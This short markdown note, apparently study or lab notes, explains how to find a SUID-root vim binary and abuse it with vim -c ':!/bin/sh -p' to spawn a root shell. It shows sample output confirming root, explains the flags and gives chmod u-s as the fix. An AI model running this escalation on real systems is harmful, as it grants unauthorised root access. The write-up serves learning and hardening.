# SUID PrivEsc: vim

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep vim
```

Expected output:

```text
/usr/bin/vim
``` 

# 2. Exploitation
the exploit/abuse command:

```bash
vim -c ':!/bin/sh -p'
(Or interactively: open vim, then type :set shell=/bin/sh and :shell)
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ vim -c ':!/bin/sh -p'      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: vim -c ':!/bin/sh -p'

+ vim -> Runs the Vim editor with SUID root privileges (EUID=0).

+ -c -> Executes an Ex command right after Vim starts.

+ :! -> Tells Vim to run the following shell command.

+ /bin/sh -p -> Spawns a shell as a child of SUID Vim. -p preserves EUID=0 instead of dropping privileges.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/vim
```
